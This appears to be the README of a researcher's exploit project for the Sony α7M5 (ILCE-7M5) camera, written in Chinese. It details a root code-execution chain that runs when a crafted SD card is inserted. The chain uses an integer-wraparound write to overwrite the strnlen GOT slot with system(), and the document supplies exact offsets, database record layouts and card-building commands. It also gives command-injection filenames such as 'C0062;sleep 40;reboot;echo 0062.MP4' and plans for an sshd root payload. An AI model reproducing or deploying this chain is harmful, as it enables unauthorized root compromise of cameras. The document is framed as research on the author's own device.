# Sony A7M5（ILCE-7M5）SD 卡插卡即执行 — 原理与使用

> 授权范围：仅限用户自有设备（Sony α7M5，固件 35020_04.2026041302）的安全研究。
> 每轮迭代的完整过程结论见 [DEVLOG.md](DEVLOG.md)；本文件只保留稳定的原理与操作方法。

## 0. 一句话

相机插卡时若 `DATABASE.BIN`（SIDB 卡数据库）与卡上媒体文件状态不一致，会走"修复"流程
（ProvisionalRepairM4）；该流程写库记录时用 **32 位乘法 idx×recsize 做记录寻址**，可回绕出
数据库池，形成 **池外任意偏移写 32 字节** 原语。把偏移算准库内 `strnlen` 的 GOT 槽、
数据填 `system` 地址，随后同一流程自己调 `strnlen(记录路径)` —— 实际执行
`system("A:/…<触发文件名>")`，文件名内含分号命令即得 root 命令执行。

## 1. 触发链（插卡自动，全程无交互）

```
插卡
 └─ mpr::_Load (0xdf8a8)
     ├─ sidb::Load(DATABASE.BIN) 成功 → sb_sidbLoaded=1
     ├─ MEDIAPRO.XML 解析成功       → sb_mediaProLoaded=1   ← 修复的硬门(§3.3)
     └─ ProvisionalRepairM4(slot, a1=0, a2=0) (0xded48)
         ├─ MakeM4RootSubFolder：补齐 CLIP/SUB/TAKE/THMBNL/WAV 目录
         ├─ FindM4Object：枚举 CLIP/ → std::map<clip#, 文件信息>
         │    · key=片段号(MP4 取 name[len-8:len-4])
         │    · 同号不同前缀：首个被接受的前缀胜出，其余跳过
         │    · 收尾清洗：map 项须同时有 MAIN(MP4) 和 NRT(XML)，否则整项删除
         ├─ 记录集(GetRootSet: type0+contentType2) 与 map 按片段号归并
         ├─ 五对存在标志(MAIN/NRT/THM/SUB/WAV) + 只读属性 比较
         │    任一失配(a2=0) → Update 准备(0xdf2dc) → GetRemain 余量≠0
         │    → sidb::Update(0xffffffff, ri, 0, 0) @0xdf4d4
         └─ Update → ConvW (0x20f900, 调用点 0x2111b8)
             ├─ CreateBinaryRecord(40B 电影参数) → 池槽 108400   ← 无害落点
             ├─ CreateArrayBinaryRecord(32B)     → 池槽 108401   ← 漏洞写(§2)
             └─ 五槽循环 SUB→THM→NRT→MAIN→WAV(convw.c:657-700, 门 0x210434/46c/4a4/4dc)
                 NRT 槽先于 MAIN → sub_1f25f0(0x1f25f0)
                 其第一个 PLT 调用 = strnlen@plt(0x951c0) → GOT 已被写 →
                 system("A:/PRIVATE/M4ROOT/CLIP/<触发文件名>")
```

## 2. 漏洞与几何（写原语）

`CreateArrayBinaryRecord`（0x1f2dcc）把数组记录 32 字节数据写到
`pool + 0x10000 + (u32)(idx × recsize) + 0xc`；乘法在 32 位里回绕。

- 目标：`libmpr.so` 的 `strnlen@got = libmpr + 0x42d4b0`（`.got.plt`，RELRO 之外可写）
- 设备几何（QEMU 12 次独立冷启动的主分布）：`libmpr − pool = 0x61de8000`
- 取 **R=15187, 数组槽=108401**：`108401×15187 = 0x622054a3 = 0x61de8000 + 0x42d4b0 − 0x10000 − 0xc − 1`
  → 数组数据 **[1..8]**（小端 system 指针 `0x7ff7652598`，QEMU 主 libc 0x7ff7612000）精确落 GOT 槽
- count=108416 → 逻辑池 ≈1.65GB（真机可行：插入1 曾把 DB 扩写落盘到 1.76GB）
- variant B（delta=0x612e3000）经三模型审查确认**无可行几何**（前置 40B 写必落只读段）
- ⚠️ 真机 delta 未实测：QEMU 主分布 ≠ 真机保证。未命中时写落别处（可写→静默，
  未映射→媒体线程 SIGSEGV=卡"一直加载"但不死机），**完整开关机重抽即可，无持久损害**

## 3. 卡构造要点

### 3.1 分区
| 分区 | 文件系统 | 卷标 | 用途 |
|---|---|---|---|
| p1 | exFAT | `A7C2CAM` | 相机可见区（DB/媒体/XML） |
| p2 | ext2 | `A7C2DUMP` | root 载荷（成功后由 m5boot.sh 使用） |

### 3.2 p1 文件
- `PRIVATE/DATABASE/DATABASE.BIN` —— `build_card.py` 生成（§4.1）
- `PRIVATE/M4ROOT/MEDIAPRO.XML` —— **必须是 M5 版**（systemId=`A0CC2BFFFE3EC99F`、
  systemKind=`ILCE-7M5`、masterVersion=`XAVC-M4@2.40.00`、version=`2.60`）。
  A7C2 写过的 XML 会被 M5 拒绝 → 修复流程整个不启动（真机实证）
- `PRIVATE/M4ROOT/CLIP/`：
  - `C0062.MP4`（真实短片，从相机录制获得）+ `C0062M01.XML`
  - 触发文件 `C0062;sleep 40;reboot;echo 0062.MP4`（**内容=C0062.MP4 的副本**；
    尾部 0062 保证片段号解析与记录一致；名字序/目录序都在 C0062.MP4 之后，前缀竞争安全）
- `C0062.MP4` 置 **exFAT 只读位（attr=0x21）** —— 文件侧只读=1 vs 记录侧 0，
  这是保证 Update 被调用的**失配门**（ioctl 0x40047211 写 0x21，读回验证）

### 3.3 数据库记录（build_card.py）
| 记录 | 内容 |
|---|---|
| idx2 (string) | 触发路径 `A:/PRIVATE/M4ROOT/CLIP/C0062;sleep 40;reboot;echo 0062.MP4` |
| idx1 (type0 电影根) | clip=62、rec[0x50]=2(MAIN→idx2)、**rec[0x52]=2(NRT→idx2，关键)**、rec[0x5a]=4(数组) |
| idx4 (type3 数组) | data[0]=0x41、data[1..8]=system 指针、data[9..]=0x5a |

**rec[0x52]=2 是 v6 的关键修复**：NRT 槽直接链接触发串 → PRM4 标志匹配不覆盖路径 →
ConvW 槽循环里 NRT（首个启用槽）的 strnlen 实参=完整触发串。
⚠️ Select 恢复时会在 NRT 串 [len-11..len-8] 注入片段号（echo 0062→ec0062062）：
关键命令必须放在距串尾 ≥11 字节之前（当前 sleep 40;reboot 满足）。
（v5 曾用 rec[0x52]=0：PRM4 会把 NRT 补成 XML 文件名 → 写槽后第一笔 strnlen 实参是
XML 路径而非载荷，且垃圾返回值使 ConvW 提前中止——必败，详见 DEVLOG.md v8 节）

### 3.4 p2 载荷（当前为诊断轮，重启信号）
```
/m            wrapper: D=$PWD; sh "$D/m5/m5boot.sh" "$D"
/m5/m5boot.sh 证据落卡 + sshd 启动等（成功轮启用；ssh 密钥不入库，现场放置）
```
当前触发名只做**执行证明**（sleep 40;reboot）。打通后换完整载荷：
挂载 p2（`mount -t ext2 /dev/mmca2 t` 等多方案）→ `. /t/m` → m5boot.sh。

## 4. 使用方法

### 4.1 生成与离线验证
```bash
cd <本目录>
python3 build_card.py          # 产出 DATABASE.BIN（确定性，sha256 记录在 DEVLOG.md v8 节）
# unicorn 验证（需 unicorn 2.1.4 + capstone）：
PYTHONPATH=<unicorn目录> python3 verify2.py     # 全链: GOT 槽=system + system 收到完整触发串
PYTHONPATH=<unicorn目录> python3 flagdump.py    # Select 后五标志=MAIN1/NRT1/其余0, NRT路径=触发串
PYTHONPATH=<unicorn目录> python3 test_v6.py     # 事件序: 写池后第一笔 strnlen 实参=触发串
```

### 4.2 写卡
```bash
sudo mount -t exfat /dev/sdX1 /mnt/sd1
sudo cp DATABASE.BIN /mnt/sd1/PRIVATE/DATABASE/DATABASE.BIN
# 触发文件 = C0062.MP4 副本改名; C0062.MP4 置只读位:
sudo python3 - <<'EOF'
import fcntl, os, struct
fd = os.open('/mnt/sd1/PRIVATE/M4ROOT/CLIP/C0062.MP4', os.O_RDWR)
fcntl.ioctl(fd, 0x40047211, struct.pack('<I', 0x21))   # FAT_IOCTL_SET_ATTRIBUTES
buf = bytearray(4); fcntl.ioctl(fd, 0x80047210, buf, True); assert buf[0]&1
EOF
sync && sudo umount /mnt/sd1
```

### 4.3 真机测试与判定树（插卡后观察 ≤4 分钟）
| 现象 | 结论 | 下一步 |
|---|---|---|
| **卡根出现 `P` 文件** | **全链打通**：GOT 命中 + system 执行 + 命令跑完；`P` 内含 libmpr/池/libc 真实地址 | 换完整载荷（§3.4），此后无需再赌布局 |
| 无 `P`、卡死/一直加载 | Update 已触发，写落未映射（delta 未中） | 完整关机重开再插（每轮新抽样）；拔卡看 DB 确认 |
| 无 `P`、正常识别 | 拔卡查 DB：**变了**=Update 触发但写偏（落可写区）；**没变**=只读位未透传或修复早退 | 前者继续抽样；后者换触发方案 |

当前载荷（v8，已移除 reboot，只留写盘信号）：
`C0062;d=$(awk '$3~/exf/{print $3;exit}' /proc/mounts);cp /proc/$PPID/maps $d/P;sync;echo 0062.MP4`
DB sha256 `fee5e7182f67458219ea29c17f13f114b5a902aa3723862187b8b37cd73ec5b7`
- 每轮 Update 成功后只读=1 会被写回记录 → 同一 DB 不可重放；重测需重写 DB 或翻转属性
- 相机时钟约慢电脑 1.5h（对比卡上 mtime 时注意换算）

## 5. 当前状态与概率（v14, 2026-11-11 深夜）
- 触发门改为 **THM 文件存在性失配**（方案B'）: `rec[0x54]=2` + 卡上不放 `THMBNL/C0062T01.JPG` →
  PRM4 槽失配(w28)→Update, 不依赖 exFAT 只读位透传（三轮真机证伪该透传）; 详见 DEVLOG v14
- 旧 512G 卡存储链路故障已退役, 换 256G 新卡待写; busybox 无 awk → 载荷已改 grep/cut 双路径版
- 当前 DB sha256 `9df6592767fcf1c2d58f5b3453acdd801f7350949195a3776ec86970e6231f6d`; flagdump ✓, verify2 几何待修(3 活动槽改变 create 序)
- 其余风险不变: 真机 delta 未测(决定性) / FindM4Object 枚举序(低)

## 6. 文件索引
| 文件 | 用途 |
|---|---|
| `build_card.py` | v6 DB 生成器（几何断言内置） |
| `gen_db.py` | DB 底层写入/校验和 |
| `harness.py` | unicorn 基座（ELF 加载/重定位/桩） |
| `verify2.py` | 全链验证（GOT 槽+system 实参） |
| `flagdump.py` | Select 后五标志/NRT 路径探针 |
| `test_v6.py` / `test_nrt2.py` | 写池后 strnlen 事件序（v6/v5 对照） |
| `verify_prm4.py` / `load_ab.py` / `verify_repair.py` / `repair_test.py` | 历轮入口级实验 |
| `m5boot.sh` | p2 载荷（root 后动作） |
| `independent-k123/` `independent-l1234/` `work/review/` | 独立审查证据 |
| `DEVLOG.md` | 每轮迭代结论与审查记录（原 README 全文） |
